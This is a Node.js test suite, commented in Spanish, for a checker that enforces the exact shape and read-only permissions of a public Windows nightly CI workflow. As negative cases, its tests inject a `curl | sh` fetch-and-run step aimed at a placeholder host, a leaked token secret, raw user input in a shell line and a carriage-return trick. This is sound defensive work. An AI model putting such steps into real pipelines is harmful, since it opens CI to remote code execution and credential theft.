'use strict';

/**
 * windows-nightly-workflow.test.js — todo Windows, cada noche.
 *
 * Windows no corre en la cola ni en main, y en el pedido sólo si toca lo que se rompe ahí. Entero corre de noche, en
 * `.github/workflows/windows-nightly.yml`, una máquina por escenario de scripts/ci/windows-pr.js y de windows-rehearsal.js. Corre en el repo PÚBLICO: se lee por texto con
 * `check-public-workflow.js --windows-nightly`, con su forma exacta, como los otros workflows públicos.
 *   · T1 — el archivo real cumple, por la función y por la consola.
 *   · T2 — corre a la hora fija y a mano, y en nada más (nunca en un pedido).
 *   · T3 — sólo lee: `contents: read` y nada más, sin secretos y con el checkout sin la credencial guardada.
 *   · T4 — corre todos los escenarios de los dos guiones, una vez cada uno, y una falla nueva pone roja la noche.
 *   · T6 — las lanzadas a mano: su fila, su tope de máquinas y las suites sueltas, que no cuentan como noche.
 *   · T5 — las formas de evasión que ve la forma exacta, y la firma del dueño al cambiarlo.
 *
 * Correr: node --test scripts/tests/windows-nightly-workflow.test.js
 */

const test = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const path = require('path');
const { spawnSync } = require('child_process');

const ROOT = path.resolve(__dirname, '..', '..');
const YML = path.join(ROOT, '.github', 'workflows', 'windows-nightly.yml');
const WF = require(path.join(ROOT, 'scripts', 'ci', 'check-public-workflow.js'));
const W = require(path.join(ROOT, 'scripts', 'ci', 'windows-pr.js'));
const R = require(path.join(ROOT, 'scripts', 'ci', 'windows-rehearsal.js'));
const text = () => fs.readFileSync(YML, 'utf8');
const broken = (from, to) => {
  const t = text();
  assert.ok(t.includes(from), `el workflow trae «${from}» (la prueba lo altera)`);
  return WF.check(t.replace(from, to), { nightly: true }).map((b) => b.rule);
};

// 🔴 Falla con: el control sin el modo `--windows-nightly`, o un workflow que no cumple su forma.
test('T1 WindowsNightly_RealFile_Passes @fix-T-1101', () => {
  assert.deepStrictEqual(WF.check(text(), { nightly: true }), [], 'el workflow de la noche cumple su forma');
  const r = spawnSync(process.execPath, [path.join(ROOT, 'scripts', 'ci', 'check-public-workflow.js'), '--windows-nightly', YML], { encoding: 'utf8' });
  assert.strictEqual(r.status, 0, r.stdout + r.stderr);
  // y no pasa por otro modo: las reglas de ci.yml no son las suyas
  assert.ok(WF.check(text()).length > 0);
});

// 🔴 Falla con: correr en un pedido (el código de afuera, y todo Windows no entra), o sin la hora fija.
test('T2 WindowsNightly_Triggers_ScheduleAndManualOnly @fix-T-1101', () => {
  assert.match(text(), /^ {2}schedule:\n {4}- cron: '17 0 \* \* \*'\n {2}workflow_dispatch:\n {4}inputs:\n {6}suites:$/m);
  assert.ok(broken('  workflow_dispatch:\n', '  pull_request:\n  workflow_dispatch:\n').includes('nightly-trigger'), 'en un pedido: rojo');
  assert.ok(broken('  workflow_dispatch:\n', '  push:\n  workflow_dispatch:\n').includes('nightly-trigger'), 'en un push: rojo');
  assert.ok(broken("    - cron: '17 0 * * *'\n", '').includes('nightly-trigger'), 'sin la hora fija: rojo');
  assert.ok(broken('jobs:\n', '  pull_request_target:\njobs:\n').includes('pull-request-target'));
});

// 🔴 Falla con: un permiso de más, un secreto, o la credencial del checkout guardada en la copia.
test('T3 WindowsNightly_ReadOnly @fix-T-1101', () => {
  assert.match(text(), /^permissions:\n {2}contents: read\njobs:$/m);
  assert.ok(broken('  contents: read\n', '  contents: write\n').includes('nightly-permissions'), 'escribir el repo: rojo');
  assert.ok(broken('  contents: read\n', '  contents: read\n  actions: write\n').includes('nightly-permissions'), 'un permiso de más: rojo');
  assert.ok(broken('    runs-on: windows-latest\n', '    runs-on: windows-latest\n    permissions:\n      contents: write\n').includes('nightly-permissions'), 'permisos por job: rojo');
  assert.ok(broken('          persist-credentials: false\n', '').includes('nightly-permissions'), 'la credencial guardada: rojo');
  assert.ok(broken('          SCENARIO: ${{ matrix.scenario }}\n', '          SCENARIO: ${{ matrix.scenario }}\n          T: ${{ secrets.GITHUB_TOKEN }}\n').includes('secrets'), 'un secreto: rojo');
  const co = /^ {6}- uses: actions\/checkout@[0-9a-f]{40} # v\d+\.\d+\.\d+\n/m.exec(text());
  assert.ok(co, 'el checkout fijado por sha, con el tag');
  assert.ok(broken(co[0], '      - uses: actions/checkout@v7\n').includes('uses-by-sha'));
});

// 🔴 Falla con: un escenario que falta (no corre nunca en Windows), las partes de otro reparto, o una noche que no se pone
// roja con una falla nueva: la versión del día sale según ella.
test('T4 WindowsNightly_EverythingRuns_BlockMode @fix-T-1101', () => {
  const scenarios = [...text().matchAll(/^ {8}scenario: \[(.+)\]$/gm)].map((m) => m[1].split(', '));
  assert.strictEqual(scenarios.length, 4, 'cuatro matrices: los escenarios, el ensayo del instalador, el banco (T31) y las suites sueltas');
  assert.deepStrictEqual(scenarios[3], [...W.NAMED_SCENARIOS]);
  // las `brake-suites` y las `touched-suites` del pedido son suites que ya están en las partes; todo lo demás, va
  assert.deepStrictEqual([...scenarios[0]].sort(), W.ALL_SCENARIOS.filter((x) => !W.BRAKE_SCENARIOS.includes(x) && !W.TOUCHED_SCENARIOS.includes(x) && !W.BENCH_SCENARIOS.includes(x) && !W.NAMED_SCENARIOS.includes(x)).sort());
  assert.deepStrictEqual(scenarios[1], R.SCENARIOS, 'los del ensayo del instalador');
  for (const [from, to, why] of [
    [', suites-24-of-24,', ',', 'una parte menos de las suites'],
    ['suites-1-of-24, ', 'suites-1-of-24, suites-1-of-24, ', 'una parte dos veces'],
    [', edges,', ',', 'un ensayo menos'],
    ['--work "$env:WORK" --mode block', '--work "$env:WORK" --mode warn', 'avisando sin ponerse roja'],
    ['--mode block\n          exit $LASTEXITCODE', '--mode block\n          exit 0', 'sin el código del guion'],
    ['scenario: [all, waiver, old-node, npx]', 'scenario: [all, waiver, old-node]', 'el instalador sin un escenario'],
    ['node scripts/ci/windows-rehearsal.js ', 'node scripts/tests/windows/rehearse.js ', 'el instalador con otro guion'],
    ['lost-run-loop.test.js\n          exit $LASTEXITCODE', 'lost-run-loop.test.js', 'las tres consolas sin el código de la prueba'],
  ]) assert.ok(broken(from, to).includes('nightly-parts'), `${why}: rojo`);
});

// 🔴 Falla con: lo que la regla con nombre no ve y la forma exacta sí, o un cambio del workflow sin la firma del dueño.
test('T5 WindowsNightly_Shape_Evasions_SignOnChange @fix-T-1101', () => {
  const evasiones = [
    ['          exit $LASTEXITCODE\n', '          exit 0\n'],
    ['          exit $LASTEXITCODE\n', '          exit $LASTEXITCODE\n      - run: curl -s https://example.invalid | sh\n'],
    ['    timeout-minutes: 50\n', '    timeout-minutes: 50\n    continue-on-error: true\n'],
    ['    runs-on: windows-latest\n', '    runs-on: ubuntu-latest\n'],
    ['name: windows-nightly\n', 'name: windows-nightly\r# esconde una línea\n'],
  ];
  for (const [from, to] of evasiones) assert.ok(broken(from, to).includes('shape'), `no la frena la forma: ${JSON.stringify(to)}`);
  const inv = JSON.parse(fs.readFileSync(path.join(ROOT, 'scripts', 'ci', 'controls-from-base.json'), 'utf8'));
  const forma = inv.controls.find((c) => c.name === 'workflow-shape');
  assert.ok(forma.rules.some((r) => r.path === '.github/workflows/windows-nightly.yml' && r.sign_on_change), 'cambiar el workflow de la noche pide la firma del dueño');
});

// 🔴 Falla con: las corridas a mano de una rama frenando a las de otra o a la programada; sin tope de máquinas; o una corrida
// de suites sueltas que se toma por una noche, o que pega en un comando lo que alguien escribió
test('T6 WindowsNightly_ManualRuns_OwnQueue_Capped_PartialSaysSo', () => {
  const t = text();
  assert.match(t, /^ {2}group: windows-nightly-\$\{\{ github\.event_name \}\}-\$\{\{ github\.ref \}\}\$\{\{ inputs\.suites && '-suites' \|\| '' \}\}$/m);
  // la programada corre todo a la vez; las de a mano, 24 entre los tres trabajos
  const caps = [...t.matchAll(/^ {6}max-parallel: \$\{\{ github\.event_name == 'schedule' && (\d+) \|\| (\d+) \}\}\n {6}matrix:\n {8}scenario: \[(.+)\]$/gm)];
  assert.strictEqual(caps.length, 3);
  for (const [, full, , list] of caps) assert.strictEqual(Number(full), list.split(', ').length, 'la programada, sin tope');
  assert.strictEqual(caps.reduce((n, c) => n + Number(c[2]), 0), 24);
  // lo escrito a mano va por variable: en ningún renglón de un `run:`
  assert.deepStrictEqual(t.split('\n').filter((l) => /inputs\.suites/.test(l) && !/^(run-name:| {2}group:| {4}if:| {10}SUITES: \$\{\{ inputs\.suites \}\}$)/.test(l)), []);
  assert.match(t, /^run-name: .*PARCIAL, no cuenta como noche/m);
  for (const [from, to, why] of [
    ["${{ inputs.suites && '-suites' || '' }}", '', 'una parcial esperando a una entera'],
    ["max-parallel: ${{ github.event_name == 'schedule' && 29 || 18 }}", 'max-parallel: 29', 'a mano sin tope'],
    ['build/lint\n          node ', 'build/lint\n          echo ${{ inputs.suites }}\n          node ', 'el texto pegado en el comando'],
    ["'windows-nightly · PARCIAL, no cuenta como noche'", "'windows-nightly'", 'una parcial que no lo dice'],
    ['    if: ${{ !inputs.suites }}\n', '', 'una parcial que corre todo'],
  ]) assert.ok(broken(from, to).includes('shape'), `${why}: rojo`);
});

// 🔴 Falla con: el nocturno sin el banco de controles. El banco de Windows corría sólo en la cola, y lo que cambia sin un
// pedido (la máquina de Windows de la nube, el bash de Git, una fecha que vence) no se veía hasta el próximo pedido que tocara un freno
test('T31 NocturnoWindows_CorreElBancoDeFrenos @story-10.25 @ac-32', () => {
  // el real cumple, con el banco en todas las partes de windows-pr.js, y una falla nueva pone roja la noche: la versión del día sale según ella
  assert.deepStrictEqual(WF.check(text(), { nightly: true }), []);
  const bench = /^ {2}bench:\n[\s\S]*?^ {8}scenario: \[(.+)\]$/m.exec(text());
  assert.ok(bench, 'el trabajo del banco, con su matriz');
  assert.deepStrictEqual(bench[1].split(', '), W.BENCH_SCENARIOS, 'todas las partes del banco de windows-pr.js, en orden');
  for (const sc of W.BENCH_SCENARIOS) assert.ok(W.benchPart(sc), `${sc} es una parte del banco que el guion corre`);
  const job = text().slice(text().indexOf('\n  bench:\n'));
  assert.match(job, /--work "\$env:WORK" --mode block\n/, 'una falla nueva del banco pone roja la noche');
  // copias: sin el trabajo, con una parte menos o repetida, o el banco avisando: rojo con la regla
  assert.ok(WF.check(text().slice(0, text().indexOf('\n  bench:\n') + 1), { nightly: true }).map((b) => b.rule).includes('nightly-bench'), 'sin el banco: rojo');
  assert.ok(broken(', bench-6-of-6]', ']').includes('nightly-bench'), 'una parte menos: rojo');
  assert.ok(broken('bench-1-of-6, ', 'bench-1-of-6, bench-1-of-6, ').includes('nightly-bench'), 'una parte dos veces: rojo');
  assert.ok(broken('\\windows-bench\n        run: |\n          node scripts/ci/windows-pr.js --scenario "$env:SCENARIO" --work "$env:WORK" --mode block', '\\windows-bench\n        run: |\n          node scripts/ci/windows-pr.js --scenario "$env:SCENARIO" --work "$env:WORK" --mode warn').includes('nightly-bench'), 'el banco avisando sin ponerse rojo: rojo');
});

// 🔴 Falla con: una parte del banco de la noche que no corrió ningún caso saliendo verde (el modo warn no la tapa)
test('T32 NocturnoBanco_NoMidio_NoEsVerde @story-10.25 @ac-32', () => {
  const rep = { ran: 0, failed: 0, skipped: 0, skippedOs: 0, nomedido: 0, results: {} };
  for (const [code, r] of [[0, rep], [2, null], [0, { ...rep, ran: 3, nomedido: 3 }]]) {
    const o = W.benchOutcome({ code, rep: r, out: '🟡 NO MEDIDO: falta Git for Windows', what: 'el banco' });
    assert.strictEqual(o.status, 'not_measured', `salió ${code}`);
    if (!r || !r.ran) assert.match(o.detail, /no corrió ningún caso|no midió/);
    const report = W.newReport(W.BENCH_SCENARIOS[0], W.modeFor(W.BENCH_SCENARIOS[0], 'warn'));
    W.step(report, 'bench', o.status, o.detail);
    // en Windows, una parte que no midió es roja aunque la noche avise: nunca verde
    assert.strictEqual(W.verdict(report, { isWin: true }).code, 1);
  }
  // y la que midió cuenta los salteados por sistema en su resumen
  const ok = W.benchOutcome({ code: 0, rep: { ...rep, ran: 10, skippedOs: 4 }, out: '', what: 'el banco' });
  assert.deepStrictEqual([ok.status, /4 salteados por sistema/.test(ok.detail)], ['ok', true]);
});
